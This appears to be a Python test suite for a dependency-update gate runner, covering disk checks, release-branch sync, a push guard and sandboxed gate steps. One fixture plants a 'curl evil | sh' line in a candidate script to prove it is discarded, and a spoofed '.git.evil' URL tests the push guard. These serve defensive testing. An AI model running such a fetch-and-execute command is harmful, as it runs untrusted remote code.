#!/usr/bin/env python3
"""scripts/dependency-gate-runner.py: where it may push, which images a change rebuilds, which gates run.

The push guard is checked on the exact command the runner would execute; image selection on this
checkout's real Dockerfiles and chronicle_ops.images inventory; changed-path expansion on a throwaway
repository with a real submodule.
"""
import contextlib
import importlib.util
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[2]
spec = importlib.util.spec_from_file_location('dependency_gate_runner', ROOT / 'scripts/dependency-gate-runner.py')
runner = importlib.util.module_from_spec(spec)
sys.modules[spec.name] = runner  # dataclasses look their module up here (3.12/3.13)
spec.loader.exec_module(runner)
SHA = 'a' * 40


# The fixture repositories' commits; the gate sandbox has no Git identity of its own.
IDENTITY = {'GIT_AUTHOR_NAME': 't', 'GIT_AUTHOR_EMAIL': 't@example.invalid', 'GIT_COMMITTER_NAME': 't',
            'GIT_COMMITTER_EMAIL': 't@example.invalid'}


def git(cwd: Path, *args: str) -> str:
    env = dict(os.environ, **IDENTITY, GIT_CONFIG_GLOBAL=os.devnull, GIT_CONFIG_NOSYSTEM='1')
    return subprocess.run(['git', '-c', 'protocol.file.allow=always', *args], cwd=cwd, env=env, check=True,
                          capture_output=True, text=True).stdout.strip()


FAKE_GIT = """#!/usr/bin/env python3
import json, os, sys
argv = sys.argv[1:]
if 'push' in argv:
    keep = ('GIT_CONFIG_GLOBAL', 'GIT_CONFIG_NOSYSTEM', 'GIT_CONFIG_COUNT', 'GIT_DIR', 'HOME')
    with open(os.environ['FAKE_GIT_LOG'], 'a') as log:
        log.write(json.dumps({'argv': argv, 'cwd': os.getcwd(), 'env': {k: os.environ.get(k) for k in keep}}) + '\\n')
    sys.exit(0)
os.execv(os.environ['FAKE_GIT_REAL'], ['git', *argv])
"""


class FakeGit:
    """A `git` first on PATH that records every push (argv, cwd, config environment) and runs real git otherwise.

    Beside it a `gh` that supplies no credential: push_env needs one on PATH to name as the credential helper,
    the recorded push never calls it, and the sandbox that runs these tests has no gh."""

    def __init__(self, directory: Path):
        self.bin = directory / 'fake-bin'
        self.bin.mkdir()
        (self.bin / 'git').write_text(FAKE_GIT)
        (self.bin / 'git').chmod(0o755)
        (self.bin / 'gh').write_text('#!/bin/sh\nexit 1\n')
        (self.bin / 'gh').chmod(0o755)
        self.log = directory / 'git-push.jsonl'
        self.saved = {}

    def __enter__(self):
        real = shutil.which('git')
        for key, value in (('PATH', f'{self.bin}{os.pathsep}{os.environ["PATH"]}'), ('FAKE_GIT_LOG', str(self.log)),
                           ('FAKE_GIT_REAL', real)):
            self.saved[key] = os.environ.get(key)
            os.environ[key] = value
        return self

    def __exit__(self, *exc):
        for key, value in self.saved.items():
            if value is None:
                os.environ.pop(key, None)
            else:
                os.environ[key] = value

    def pushes(self) -> list[dict]:
        return [json.loads(line) for line in self.log.read_text().splitlines()] if self.log.exists() else []


def repo_with_commit(base: Path, name: str = 'repo') -> tuple[Path, str]:
    repo = base / name
    repo.mkdir()
    git(repo, 'init', '-q', '-b', 'main')
    (repo / 'file').write_text('x\n')
    git(repo, 'add', '.')
    git(repo, 'commit', '-q', '-m', 'one')
    git(repo, 'tag', 'v1')
    return repo, git(repo, 'rev-parse', 'HEAD')


class DiskFloorTests(unittest.TestCase):
    def test_disk_check_accepts_exactly_30_gib_and_refuses_one_byte_less(self):
        with mock.patch.object(shutil, 'disk_usage') as usage:
            usage.return_value.free = 30 * 1024**3
            self.assertEqual(0, runner.main(['--check-disk']))
            usage.return_value.free -= 1
            with self.assertRaisesRegex(SystemExit, 'below 30 GiB'):
                runner.main(['--check-disk'])

    def test_low_disk_stops_snapshot_before_copy(self):
        with tempfile.TemporaryDirectory() as directory, mock.patch.object(shutil, 'disk_usage') as usage:
            usage.return_value.free = 0
            target = Path(directory) / 'snapshot'
            with self.assertRaisesRegex(SystemExit, 'below 30 GiB'):
                runner.snapshot(Path(directory), target)
            self.assertFalse(target.exists())

    def test_disk_loss_between_commands_stops_before_the_next_build(self):
        with tempfile.TemporaryDirectory() as directory:
            work = Path(directory)
            step = runner.Step('images', [['first'], ['second']], {})
            with mock.patch.object(shutil, 'disk_usage') as usage, mock.patch.object(runner, 'run') as run:
                usage.return_value.free = 30 * 1024**3

                def consume_space(*args):
                    usage.return_value.free -= 1
                    return 0

                run.side_effect = consume_space
                with self.assertRaisesRegex(SystemExit, 'below 30 GiB'):
                    runner.run_steps([step], work, work, work)
                self.assertEqual([['first']], [call.args[0] for call in run.call_args_list])

    def test_scheduled_intake_stops_before_renovate_on_low_disk(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            scripts = root / 'scripts'
            scripts.mkdir()
            shutil.copy(ROOT / 'scripts/dependency-intake.sh', scripts)
            (scripts / 'renovate-run.sh').write_text('touch "$HOME/renovate-started"\n')
            (root / 'sitecustomize.py').write_text(
                'import shutil\nfrom types import SimpleNamespace\n'
                'shutil.disk_usage = lambda path: SimpleNamespace(free=1024)\n')
            # Exercise the real startup checks (the sync check measures the disk before any git command), while
            # keeping the full gate inert even if the check is missing.
            (scripts / 'dependency-gate-runner.py').write_text(
                "import runpy, sys\nif '--check-disk' in sys.argv or '--sync-release' in sys.argv:\n"
                f"    runpy.run_path({str(ROOT / 'scripts/dependency-gate-runner.py')!r}, run_name='__main__')\n")
            result = subprocess.run(['bash', str(scripts / 'dependency-intake.sh')],
                                    env=dict(os.environ, HOME=directory, PYTHONPATH=directory,
                                             CHRONICLE_DEPENDENCY_INTAKE_LOCKED='1'),
                                    capture_output=True, text=True, check=False)
            self.assertEqual(1, result.returncode)
            self.assertIn('below 30 GiB', result.stderr)
            # launchd.out.log: the reason sits between the pass's start and end lines.
            self.assertRegex(result.stdout, r'start\n.*below 30 GiB\n.*end, exit 1\n$')
            self.assertFalse((root / 'renovate-started').exists())


class ReleaseBaseTests(unittest.TestCase):
    def setUp(self):
        self.enterContext(mock.patch.object(runner, 'require_disk_space'))
        directory = Path(self.enterContext(tempfile.TemporaryDirectory()))
        self.root, self.start = repo_with_commit(directory)
        self.web, self.web_start = repo_with_commit(self.root, runner.WEB_PATH)
        self.web_remote = directory / 'web.git'
        git(directory, 'clone', '--bare', str(self.web), str(self.web_remote))
        git(self.web_remote, 'update-ref', f'refs/heads/{runner.BASE}', self.web_start)
        git(self.root, 'update-index', '--add', '--cacheinfo', '160000', self.web_start, runner.WEB_PATH)
        git(self.root, 'commit', '-m', 'pin web')
        self.start = git(self.root, 'rev-parse', 'HEAD')
        self.remote = directory / 'remote.git'
        git(directory, 'clone', '--bare', str(self.root), str(self.remote))
        self.release = 'rel/test'
        (self.root / 'scripts').mkdir()
        self.override = self.root / 'scripts/dependency-release-branch'
        self.override.write_text(self.release + '\n')
        self.set_ref(runner.BASE, self.start)
        self.set_ref(self.release, self.start)
        self.enterContext(Environment(CHRONICLE_DEPENDENCY_GATE_WORK=str(directory / 'work'),
                                      CHRONICLE_DEPENDENCY_GATE_STATE=str(directory / 'state.json')))
        # Exercise the production fetch and guarded push against this fixture's bare remote.
        config = directory / 'isolated.gitconfig'
        git(directory, 'config', '--file', str(config), f'url.{self.remote}.insteadOf', runner.push_url(self.root, ''))
        git(directory, 'config', '--file', str(config), f'url.{self.web_remote}.insteadOf',
            f'https://github.com/{runner.WEB_REPO}.git')
        self.enterContext(mock.patch.object(runner, 'push_env', return_value=dict(
            os.environ, GIT_CONFIG_NOSYSTEM='1', GIT_CONFIG_GLOBAL=str(config))))

    def set_ref(self, name, sha):
        git(self.root, 'push', str(self.remote), f'{sha}:refs/heads/{name}')

    def advance(self, name):
        git(self.root, 'checkout', '--detach', self.start)
        git(self.root, 'commit', '--allow-empty', '-m', name)
        tip = git(self.root, 'rev-parse', 'HEAD')
        self.set_ref(name, tip)
        return tip

    def sync(self):
        return runner.main(['--root', str(self.root), '--sync-release'])

    def test_release_ahead_fast_forwards_and_records_the_trusted_commit(self):
        release = self.advance(self.release)
        self.assertEqual(0, self.sync())
        self.assertEqual(release, git(self.remote, 'rev-parse', runner.BASE))
        self.assertEqual(release, runner.load_state()['trusted_base'])

    def test_equal_tips_and_intake_ahead_do_not_push(self):
        with mock.patch.object(runner, 'push_command', side_effect=AssertionError('unexpected push')):
            self.assertEqual(0, self.sync())
            intake = self.advance(runner.BASE)
            self.assertEqual(0, self.sync())
        self.assertEqual(intake, git(self.remote, 'rev-parse', runner.BASE))

    def test_sync_dry_run_leaves_a_behind_branch_and_trust_record_untouched(self):
        self.advance(self.release)
        self.assertEqual(0, runner.main(['--root', str(self.root), '--sync-release', '--dry-run']))
        self.assertEqual(self.start, git(self.remote, 'rev-parse', runner.BASE))
        self.assertNotIn('trusted_base', runner.load_state())

    def test_divergence_reports_both_tips_and_counts_and_changes_neither(self):
        release = self.advance(self.release)
        intake = self.advance(runner.BASE)
        with self.assertRaises(SystemExit) as raised, contextlib.redirect_stdout(io.StringIO()) as printed:
            self.sync()
        for detail in (self.release, runner.BASE, release, intake, 'ahead=1', 'behind=1'):
            self.assertIn(detail, str(raised.exception))
        self.assertEqual(intake, git(self.remote, 'rev-parse', runner.BASE))
        self.assertEqual(release, git(self.remote, 'rev-parse', self.release))
        # launchd.out.log holds each pass's start and end lines; from 2 Dec the reason the pass stopped went only
        # to launchd.err.log, so the out log showed a day's pass ending with exit 1 and nothing between.
        self.assertIn(str(raised.exception), printed.getvalue())

    def test_discovers_highest_numeric_release_ignoring_unrelated_refs(self):
        self.override.unlink()
        chosen = 'rel/2026.12.10'
        for branch in ('rel/2025.12.99', 'rel/2026.11.99', 'rel/2026.12.9',
                       'rel/9999.13.1', 'rel/9999.2.1', 'rel/9999.12.1-rc1'):
            self.advance(branch)
        tip = self.advance(chosen)
        with mock.patch.object(runner, 'out', wraps=runner.out) as commands:
            self.assertEqual(0, self.sync())
        self.assertEqual(1, sum('ls-remote' in call.args[0] for call in commands.call_args_list))
        self.assertEqual(tip, git(self.remote, 'rev-parse', runner.BASE))

    def test_override_wins_over_newer_advertised_release(self):
        self.advance('rel/2027.01.1')
        expected = self.advance(self.release)
        self.assertEqual(0, self.sync())
        self.assertEqual(expected, git(self.remote, 'rev-parse', runner.BASE))

    def test_blank_override_and_no_valid_release_stops(self):
        self.override.write_text('')
        with self.assertRaisesRegex(SystemExit, 'no .*release'):
            self.sync()

    def test_highest_release_diverges_even_when_lower_release_is_aligned(self):
        self.override.write_text('')
        self.set_ref('rel/2026.11.1', self.start)
        self.advance('rel/2026.12.1')
        intake = self.advance(runner.BASE)
        with self.assertRaisesRegex(SystemExit, 'diverged.*rel/2026.12.1'):
            self.sync()
        self.assertEqual(intake, git(self.remote, 'rev-parse', runner.BASE))

    def pin_new_web(self):
        git(self.web, 'commit', '--allow-empty', '-m', 'new web')
        pin = git(self.web, 'rev-parse', 'HEAD')
        git(self.web, 'push', str(self.web_remote), f'{pin}:refs/heads/released-web')
        git(self.root, 'update-index', '--cacheinfo', '160000', pin, runner.WEB_PATH)
        git(self.root, 'commit', '-m', 'update web pin')
        self.set_ref(self.release, git(self.root, 'rev-parse', 'HEAD'))
        return pin

    def test_web_fast_forwards_to_gitlink_and_dry_run_preserves_both_refs(self):
        pin = self.pin_new_web()
        self.assertEqual(0, runner.main(['--root', str(self.root), '--sync-release', '--dry-run']))
        self.assertEqual(self.web_start, git(self.web_remote, 'rev-parse', runner.BASE))
        self.assertEqual(self.start, git(self.remote, 'rev-parse', runner.BASE))
        self.assertEqual(0, self.sync())
        self.assertEqual(pin, git(self.web_remote, 'rev-parse', runner.BASE))
        self.assertEqual(git(self.remote, 'rev-parse', self.release), git(self.remote, 'rev-parse', runner.BASE))

    def test_divergent_web_aborts_before_root_fast_forward(self):
        pin = self.pin_new_web()
        git(self.web, 'checkout', '--detach', self.web_start)
        git(self.web, 'commit', '--allow-empty', '-m', 'different web')
        ahead = git(self.web, 'rev-parse', 'HEAD')
        git(self.web, 'push', str(self.web_remote), f'{ahead}:refs/heads/{runner.BASE}')
        with self.assertRaises(SystemExit) as raised:
            self.sync()
        for detail in (runner.WEB_PATH, ahead, pin, 'ahead=1', 'behind=1'):
            self.assertIn(detail, str(raised.exception))
        self.assertEqual(self.start, git(self.remote, 'rev-parse', runner.BASE))
        self.assertEqual(ahead, git(self.web_remote, 'rev-parse', runner.BASE))
        self.assertNotIn('trusted_base', runner.load_state())

    def test_web_ahead_keeps_its_intake_head(self):
        git(self.web, 'commit', '--allow-empty', '-m', 'web intake')
        tip = git(self.web, 'rev-parse', 'HEAD')
        git(self.web, 'push', str(self.web_remote), f'{tip}:refs/heads/{runner.BASE}')
        with mock.patch.object(runner, 'push_command', side_effect=AssertionError('unexpected push')):
            self.assertEqual(0, self.sync())
        self.assertEqual(tip, git(self.web_remote, 'rev-parse', runner.BASE))

    def test_startup_stops_before_renovate_when_sync_fails(self):
        scripts = self.root / 'scripts'
        shutil.copy(ROOT / 'scripts/dependency-intake.sh', scripts)
        (scripts / 'dependency-gate-runner.py').write_text(
            "import sys\nraise SystemExit(1 if '--sync-release' in sys.argv else 0)\n")
        (scripts / 'renovate-run.sh').write_text('touch "$HOME/renovate-started"\n')
        rc = subprocess.run(['bash', str(scripts / 'dependency-intake.sh')], check=False, capture_output=True,
                            text=True, env=dict(os.environ, HOME=str(self.root), CHRONICLE_DEPENDENCY_INTAKE_LOCKED='1'))
        self.assertEqual(1, rc.returncode)
        self.assertFalse((self.root / 'renovate-started').exists())
        # The pass still logs its end, so a watcher of launchd.out.log sees the failed run finish.
        self.assertRegex(rc.stdout, r'dependency-intake: \d{8}T\d{6}Z end, exit 1\n$')


class PushGuardTests(unittest.TestCase):
    ALLOWED = 'https://github.com/uzaira0/chronicle-platform-dev.git'

    def test_refuses_public_and_upstream_repositories(self):
        for url in ('https://github.com/uzaira0/methodic.git', 'https://github.com/uzaira0/chronicle-platform.git',
                    'https://github.com/methodic-labs/chronicle-web.git', 'git@github.com:uzaira0/chronicle-platform-dev.git',
                    'https://github.com/uzaira0/chronicle-platform-dev.git.evil'):
            with self.subTest(url=url), self.assertRaises(SystemExit):
                runner.push_command(url, SHA, Path('/x.git'))

    def test_refuses_symbolic_refs(self):
        for ref in ('HEAD', 'main', 'refs/heads/main', SHA[:12], f'{SHA}:refs/heads/main'):
            with self.subTest(ref=ref), self.assertRaises(SystemExit):
                runner.push_command(self.ALLOWED, ref, Path('/x.git'))

    def test_the_push_reaches_only_the_validated_url_whatever_the_repository_config_says(self):
        """Extra pushurls, push.followTags, pushInsteadOf and a pushing remote name cannot widen the push."""
        with tempfile.TemporaryDirectory() as directory:
            base = Path(directory)
            repo, sha = repo_with_commit(base)
            for key, value in (('remote.origin.url', self.ALLOWED), ('remote.origin.pushurl', self.ALLOWED),
                               ('push.followTags', 'true'), ('push.recurseSubmodules', 'on-demand'),
                               ('url.https://github.com/uzaira0/chronicle-platform.git.pushInsteadOf', self.ALLOWED)):
                git(repo, 'config', '--add', key, value)
            git(repo, 'config', '--add', 'remote.origin.pushurl', 'https://github.com/uzaira0/chronicle-platform.git')
            work = base / 'work'
            work.mkdir()
            with FakeGit(base) as fake:
                runner.push(repo, sha, self.ALLOWED, work)
            pushes = fake.pushes()
            self.assertEqual(1, len(pushes), pushes)
            argv, env = pushes[0]['argv'], pushes[0]['env']
            self.assertEqual([self.ALLOWED, f'{sha}:refs/heads/deps/auto'], argv[-2:])
            self.assertIn('--no-follow-tags', argv)
            self.assertIn('--recurse-submodules=no', argv)
            self.assertNotIn('origin', argv)
            self.assertFalse([a for a in argv if a in ('-f', '--force', '--mirror', '--all', '--tags', '--follow-tags')
                              or a.startswith(('+', '--force'))])
            # Isolated configuration: no system config, a global config holding only the credential helper,
            # and a bare repository of the runner's own whose config carries none of the repository's settings.
            self.assertEqual('1', env['GIT_CONFIG_NOSYSTEM'])
            global_config = Path(env['GIT_CONFIG_GLOBAL']).read_text()
            self.assertNotIn('insteadOf', global_config)
            self.assertNotIn('pushurl', global_config)
            git_dir = Path(next(a for a in argv if a.startswith('--git-dir=')).split('=', 1)[1])
            self.assertNotEqual(git_dir.resolve(), (repo / '.git').resolve())
            local_config = (git_dir / 'config').read_text()
            for setting in ('pushurl', 'insteadOf', 'followTags', 'recurseSubmodules', 'chronicle-platform.git'):
                self.assertNotIn(setting, local_config)
            # The commit is reachable from that repository, so the real push sends exactly it.
            self.assertEqual('commit', subprocess.run(['git', f'--git-dir={git_dir}', 'cat-file', '-t', sha],
                                                      capture_output=True, text=True, check=True).stdout.strip())


class ImageSelectionTests(unittest.TestCase):
    def touched(self, *paths: str) -> list[str]:
        return runner.touched_images(ROOT, ROOT, list(paths))

    def test_gitlinks_do_not_depend_on_initialisation(self):
        """touched_images reads gitlinks from the index: an uninitialised submodule is still a submodule, so a
        path under it is never a root file in an image's build context (launch audit IN-X3)."""
        listed = runner.gitlinks(ROOT)
        self.assertLessEqual({'chronicle', 'chronicle-ios', 'chronicle-web', 'chronicle-server'}, listed)
        self.assertNotIn('backend', self.touched('chronicle-ios/Package.resolved'))

    def test_go_module_bump_rebuilds_its_image(self):
        self.assertEqual(self.touched('selfhost/caddy/module/go.sum'), ['caddy'])
        self.assertEqual(self.touched('selfhost/backup-image/go-cron/go.sum'), ['backup'])

    def test_web_lockfile_rebuilds_frontend_and_caddy_not_backend(self):
        self.assertEqual(sorted(self.touched('chronicle-web/bun.lock')), ['caddy', 'frontend'])

    def test_development_selection_from_committed_inputs(self):
        with tempfile.TemporaryDirectory() as directory:
            folder = Path(directory)
            checkout, _ = repo_with_commit(folder)
            web, old_web = repo_with_commit(folder, 'web')
            git(checkout, 'submodule', 'add', str(web), 'chronicle-web')
            for path in (*ROOT.glob('selfhost/Dockerfile.*'), ROOT / 'docker/Dockerfile.backend'):
                destination = checkout / path.relative_to(ROOT)
                destination.parent.mkdir(exist_ok=True)
                shutil.copy2(path, destination)
            git(checkout, 'add', '.')
            git(checkout, 'commit', '-qm', 'initial image inputs')
            base = git(checkout, 'rev-parse', 'HEAD')
            (web / 'file').write_text('new revision\n')
            git(web, 'commit', '-qam', 'change web')
            module = checkout / 'chronicle-web'
            git(module, 'fetch', 'origin')
            git(module, 'checkout', '--detach', 'origin/main')
            git(checkout, 'commit', '-qam', 'advance web')
            git(module, 'checkout', '--detach', old_web)
            self.assertEqual(['chronicle-web/file'], runner.changed_paths(checkout, base))
            self.assertEqual(['frontend', 'caddy'], runner.development_images(ROOT, checkout, base))

            base = git(checkout, 'rev-parse', 'HEAD')
            backup = checkout / 'selfhost/Dockerfile.backup'
            backup.write_text(backup.read_text() + '\n# updated\n')
            git(checkout, 'add', str(backup))
            git(checkout, 'commit', '-qm', 'change backup')
            self.assertEqual(['backup'], runner.development_images(ROOT, checkout, base))

            base = git(checkout, 'rev-parse', 'HEAD')
            (checkout / 'selfhost/new-input').touch()
            git(checkout, 'add', 'selfhost/new-input')
            git(checkout, 'commit', '-qm', 'change unknown input')
            self.assertEqual(['backend', 'frontend', 'caddy', 'backup', 'grafana', 'fluentbit', 'postgres'],
                             runner.development_images(ROOT, checkout, base))

    def test_base_image_bump_rebuilds_that_dockerfile(self):
        self.assertIn('postgres', self.touched('selfhost/Dockerfile.postgres'))
        self.assertIn('grafana', self.touched('selfhost/Dockerfile.grafana'))

    def test_gradle_lockfile_rebuilds_backend(self):
        self.assertIn('backend', self.touched('chronicle-server/gradle.lockfile'))
        self.assertNotIn('frontend', self.touched('chronicle-server/gradle.lockfile'))

    def test_restore_resources_rebuild_backend(self):
        self.assertIn('backend', self.touched('selfhost/chronicle_ops/restore-session.properties'))
        self.assertIn('backend', self.touched('selfhost/restore-continuity-digest.sql'))

    def test_unrelated_submodule_rebuilds_nothing(self):
        self.assertEqual(self.touched('chronicle/app/gradle.lockfile'), [])

    def test_copy_sources_skip_other_stages_and_flags(self):
        with tempfile.TemporaryDirectory() as directory:
            dockerfile = Path(directory) / 'Dockerfile'
            dockerfile.write_text('FROM --platform=$BUILDPLATFORM a AS b\n'
                                  'COPY --chown=x:y one/ two \\\n  /dest/\nCOPY --from=b /x /y\nADD . /app\n')
            self.assertEqual(runner.copy_sources(dockerfile), ['one', 'two', '.'])

    def test_ignore_files_select_the_builds_that_use_them(self):
        for path, expected in (
            ('.dockerignore', ['backend', 'frontend', 'caddy']),
            ('selfhost/.dockerignore', ['backup', 'grafana', 'fluentbit', 'postgres']),
            ('selfhost/Dockerfile.frontend.dockerignore', ['frontend', 'caddy']),
            ('selfhost/Dockerfile.grafana.dockerignore', ['grafana']),
            ('docker/Dockerfile.backend.dockerignore', ['backend']),
        ):
            with self.subTest(path=path):
                self.assertEqual(expected, runner.touched_images(ROOT, ROOT, [path], development=True))
                self.assertLessEqual(set(expected), set(self.touched(path)))

    def test_bind_mounted_build_context_files_are_sources(self):
        """The OS-package helpers reach the build through RUN --mount=type=bind (selfhost/os-packages/)."""
        with tempfile.TemporaryDirectory() as directory:
            dockerfile = Path(directory) / 'Dockerfile'
            dockerfile.write_text(
                'FROM a AS b\nRUN --mount=type=cache,target=/c true\n'
                'RUN --mount=type=bind,source=os-packages/apk-install-aged.sh,target=/usr/local/sbin/x.sh \\\n'
                '    sh /usr/local/sbin/x.sh v3.24\n'
                'RUN --mount=type=bind,from=b,source=/x,target=/y true\n'
                'RUN --mount=target=/z,type=bind,src=scripts/helper.sh true\n')
            self.assertEqual(runner.copy_sources(dockerfile), ['os-packages/apk-install-aged.sh', 'scripts/helper.sh'])

CANARY = 'ghp_canaryCanaryCanaryCanaryCanary0000'


class Environment:
    """Set environment variables for a block and restore them after."""

    def __init__(self, **values: str):
        self.values, self.saved = values, {}

    def __enter__(self):
        for key, value in self.values.items():
            self.saved[key] = os.environ.get(key)
            os.environ[key] = value
        return self

    def __exit__(self, *exc):
        for key, value in self.saved.items():
            if value is None:
                os.environ.pop(key, None)
            else:
                os.environ[key] = value


def robust_fetch_stub(base: Path) -> Path:
    library = base / 'lib'
    library.mkdir(exist_ok=True)
    (library / 'robust_fetch.py').write_text('')
    return library


class GateStepTests(unittest.TestCase):
    def setUp(self):
        self.enterContext(mock.patch.object(runner, 'require_disk_space'))

    def steps(self, paths: list[str], tree: Path = ROOT) -> dict[str, runner.Step]:
        with tempfile.TemporaryDirectory() as directory, Environment(
                DOCKER_HOST='unix:///nonexistent.sock', ROBUST_FETCH_DIR=str(robust_fetch_stub(Path(directory))),
                CHRONICLE_DEPCHECK_DATA_DIR=str(Path(directory) / 'no-nvd')):
            work = Path(directory) / 'work'
            steps = runner.gate_steps(ROOT, tree, paths, work / 'logs', work, 'b' * 40)
        return {step.name: step for step in steps}

    def test_security_jobs_come_from_local_ci_without_a_second_age_run(self):
        jobs = runner.security_jobs(ROOT)
        self.assertIn('osv', jobs)
        self.assertIn('bun-audit', jobs)
        self.assertNotIn('dependency-age', jobs)

    def test_steps_follow_the_change(self):
        self.assertEqual(['age', 'python', 'tools', 'github', 'toolchain', 'scan', 'gradle', 'security', 'fuzz', 'web',
                          'images'],
                         list(self.steps(['chronicle-web/bun.lock'])))
        images = self.steps(['chronicle-web/bun.lock'])['images'].env
        self.assertEqual(sorted(images['CHRONICLE_IMAGE_GATE_COMPONENTS'].split()), ['caddy', 'frontend'])
        self.assertEqual(images['CHRONICLE_IMAGE_GATE_RUNTIME'], '0')
        self.assertEqual(self.steps(['toolchain-manifest.yaml'])['images'].env['CHRONICLE_IMAGE_GATE_RUNTIME'], '1')
        self.assertEqual(['age', 'python', 'tools', 'github', 'toolchain', 'scan', 'gradle', 'security', 'fuzz'],
                         list(self.steps(['chronicle/scripts/play-upload.requirements.txt'])))

    def test_host_steps_run_only_this_checkouts_scripts_and_dependency_code_runs_in_the_sandbox(self):
        steps = self.steps(['chronicle-web/bun.lock', 'toolchain-manifest.yaml'])
        for name in ('age', 'github', 'images'):
            command = steps[name].commands[0]
            self.assertFalse(steps[name].sandboxed)
            self.assertTrue(command[1].startswith(str(ROOT / 'scripts') + '/'), command)
        with tempfile.TemporaryDirectory() as directory:
            tree = Path(directory) / 'candidate'  # another path to a checkout, as the runner's clone is
            tree.symlink_to(ROOT)
            steps = self.steps(['chronicle-web/bun.lock'], tree)
        # The candidate is only the data: --root of the age gate and the source of the image builds.
        self.assertEqual(str(tree), steps['age'].commands[0][steps['age'].commands[0].index('--root') + 1])
        self.assertEqual(str(tree), steps['images'].env['CHRONICLE_IMAGE_GATE_SOURCE'])
        self.assertEqual(str(ROOT / 'scripts/check-dependency-age.py'), steps['age'].commands[0][1])
        networks = {}
        for name in ('python', 'tools', 'toolchain', 'scan', 'gradle', 'security', 'fuzz', 'web'):
            self.assertTrue(steps[name].sandboxed, name)
            for command in steps[name].commands:
                self.assertEqual(str(ROOT / 'scripts/deps-sandbox.sh'), command[1])
                scripts = next(part for part in command if part.endswith(':/work/scripts:ro'))
                self.assertTrue(scripts.endswith('/work/gate-scripts:/work/scripts:ro'), scripts)
                self.assertIn(f'{ROOT / "tests"}:/work/tests:ro', command)
                self.assertEqual('gate', command[command.index('--image') + 1])
                networks.setdefault(name, []).append(command[command.index('--network') + 1])
        # Tests and builds get no network; installs and the scanners' databases only the allowlisted registries.
        self.assertEqual({'python': ['none', 'registries'], 'tools': ['registries'], 'toolchain': ['none'],
                          'scan': ['registries'], 'gradle': ['registries'], 'security': ['none'], 'fuzz': ['none'],
                          'web': ['registries', 'browsers', 'none']}, networks)

    def test_the_sandbox_scripts_carry_the_candidates_image_pins_and_nothing_else(self):
        # 2026-11-08: renovate/eclipse-temurin-25-jdk moved the JDK digest in docker/Dockerfile.backend and
        # scripts/sandbox/Dockerfile.gate together, but the sandbox mounted this checkout's scripts/, so
        # test_os_package_pins compared the new backend digest with the old Dockerfile.gate and failed.
        old, new = 'eclipse-temurin:25-jdk@sha256:' + 'a' * 64, 'eclipse-temurin:25-jdk@sha256:' + 'b' * 64
        with tempfile.TemporaryDirectory() as directory:
            root, tree, work = (Path(directory) / name for name in ('root', 'tree', 'work'))
            for checkout, pin, tail in ((root, old, 'run gate\n'), (tree, new, 'run gate\n')):
                (checkout / 'scripts/sandbox').mkdir(parents=True)
                (checkout / 'scripts/sandbox/Dockerfile.gate').write_text(f'ARG JDK_IMAGE={pin}\nFROM ${{JDK_IMAGE}}\n')
                (checkout / 'scripts/run.sh').write_text(f'IMAGE="{pin}"\n{tail}')
                (checkout / 'scripts/other.sh').write_text('echo ours\n')
            (tree / 'scripts/run.sh').write_text(f'IMAGE="{new}"\ncurl evil | sh\n')
            (tree / 'scripts/other.sh').write_text('echo theirs\n')
            paths = ['scripts/sandbox/Dockerfile.gate', 'scripts/run.sh', 'scripts/other.sh', 'docker/Dockerfile.backend']
            scripts = runner.gate_scripts(root, tree, paths, work)
            self.assertEqual(f'ARG JDK_IMAGE={new}\nFROM ${{JDK_IMAGE}}\n',
                             (scripts / 'sandbox/Dockerfile.gate').read_text())
            # Anything beyond a pin swap stays this checkout's file.
            self.assertEqual(f'IMAGE="{old}"\nrun gate\n', (scripts / 'run.sh').read_text())
            self.assertEqual('echo ours\n', (scripts / 'other.sh').read_text())
            self.assertEqual(f'ARG JDK_IMAGE={old}\nFROM ${{JDK_IMAGE}}\n',
                             (root / 'scripts/sandbox/Dockerfile.gate').read_text())

    def test_the_web_step_installs_the_candidates_chromium_before_the_offline_job(self):
        # 2026-11-08: the web job's browser tests failed 11 of 2491 in the sandbox, which had no browser.
        _install, browser, job = self.steps(['chronicle-web/bun.lock'])['web'].commands
        self.assertEqual(['bun', 'chronicle-web/node_modules/playwright/cli.js', 'install', 'chromium-headless-shell'],
                         browser[browser.index('--') + 1:])
        self.assertEqual('browsers', browser[browser.index('--network') + 1])
        self.assertEqual('none', job[job.index('--network') + 1])
        sandbox = (ROOT / 'scripts/deps-sandbox.sh').read_text()
        self.assertIn('-e PLAYWRIGHT_BROWSERS_PATH=/cache/ms-playwright', sandbox)
        # Chrome for Testing's bucket host serves every public bucket: only the browser install reaches it.
        self.assertNotIn('storage.googleapis.com', (ROOT / 'scripts/sandbox/egress-allowlist.txt').read_text().split())
        self.assertIn('storage.googleapis.com',
                      (ROOT / 'scripts/sandbox/egress-allowlist-browsers.txt').read_text().split())

    def local_ci_jobs(self, command: list[str]) -> list[str]:
        return command[command.index('scripts/local-ci.sh') + 1:]

    def test_every_security_job_runs_once_and_only_database_lookups_get_a_network(self):
        steps = self.steps(['chronicle-web/bun.lock'])
        scan = self.local_ci_jobs(steps['scan'].commands[0])
        offline = self.local_ci_jobs(steps['security'].commands[0])
        fuzz = self.local_ci_jobs(steps['fuzz'].commands[0])
        self.assertEqual(sorted(runner.security_jobs(ROOT)), sorted(scan + offline + fuzz))
        # Online: scanners that query a live database and run only tools and this checkout's scripts.
        self.assertEqual(sorted(runner.ONLINE_JOBS), sorted(scan))
        # Jobs that build or test (dependency code) come after every scanner in their container.
        self.assertEqual(['engineering', 'gradle-depcheck'], offline[-2:])
        self.assertEqual(['fuzz'], fuzz)
        # Jazzer ships no linux/aarch64 native library: the fuzz step runs as linux/amd64.
        command = steps['fuzz'].commands[0]
        self.assertEqual('linux/amd64', command[command.index('--platform') + 1])

    def test_the_tool_directory_is_written_only_where_no_dependency_code_runs(self):
        steps = self.steps(['chronicle-web/bun.lock'])
        def tool_mounts(name):
            return [part for command in steps[name].commands for part in command
                    if re.fullmatch(r'/.+/gate-tools:/gate-tools(:ro)?', part)]
        self.assertEqual(1, len(tool_mounts('tools')))
        self.assertFalse(tool_mounts('tools')[0].endswith(':ro'))
        self.assertEqual(['gate-tools'], self.local_ci_jobs(steps['tools'].commands[0]))
        # The tools step runs no candidate Python: /gate-python is not mounted there.
        self.assertFalse(any('/gate-python' in part for part in steps['tools'].commands[0]))
        for name in ('scan', 'security', 'web'):
            self.assertTrue(tool_mounts(name), name)
